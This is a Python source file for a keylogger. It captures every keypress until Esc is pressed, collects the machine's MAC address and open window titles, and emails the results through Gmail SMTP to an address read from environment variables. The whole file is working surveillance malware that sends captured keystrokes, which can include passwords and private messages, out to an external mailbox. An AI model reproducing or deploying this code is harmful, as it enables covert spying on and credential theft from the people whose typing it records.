from pynput import keyboard
import getmac
import smtplib
import pywinctl as pwc
import os
from email.message import EmailMessage
from dotenv import load_dotenv

load_dotenv()

keys_pressed: list = []

def key_logger():
    def on_press(key):
        try:
            pressed_key = key.char
        except AttributeError:
            pressed_key = key
        keys_pressed.append(pressed_key)

    def on_release(key):
        keys_pressed.append(key)
        if key == keyboard.Key.esc:
            return False

    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()

    listener = keyboard.Listener(
        on_press=on_press,
        on_release=on_release
    )
    listener.start()

def get_mac_address():
    mac_address = getmac.get_mac_address()
    return mac_address

def get_windows():
    windows_list = pwc.getAllWindows()
    return windows_list

def send_email():
    sender_email = str(os.getenv("SENDER_EMAIL"))
    if not sender_email:
        raise RuntimeError("SENDER_EMAIL is not set. Check your .env file.")
    app_password = str(os.getenv("APP_PASSWORD"))
    if not app_password:
        raise RuntimeError("APP_PASSWORD is not set. Check your .env file.")
    receiver_email = str(os.getenv("RECEIVER_EMAIL"))
    if not receiver_email:
        raise RuntimeError("RECEIVER_EMAIL is not set. Check your .env file.")

    msg = EmailMessage()
    msg["Subject"] = "Keys logged"
    msg["From"] = sender_email
    msg["To"] = receiver_email
    msg.set_content(f"Mac Address: {get_mac_address()} \n Keys pressed: {keys_pressed} \n Windows active: {get_windows()}")

    try:
        with smtplib.SMTP_SSL("smtp.gmail.com", 465) as server:
            server.login(sender_email, app_password)
            server.send_message(msg=msg)
        print("Email sent successfully!")
    except Exception as e:
        print(f"Error sending email: {e}")

def main():
    try:
        get_mac_address()
        get_windows()
        key_logger()
        send_email()
    except Exception as e:
        print(f"Error deteced: {e}")

if __name__ == "__main__":
    main()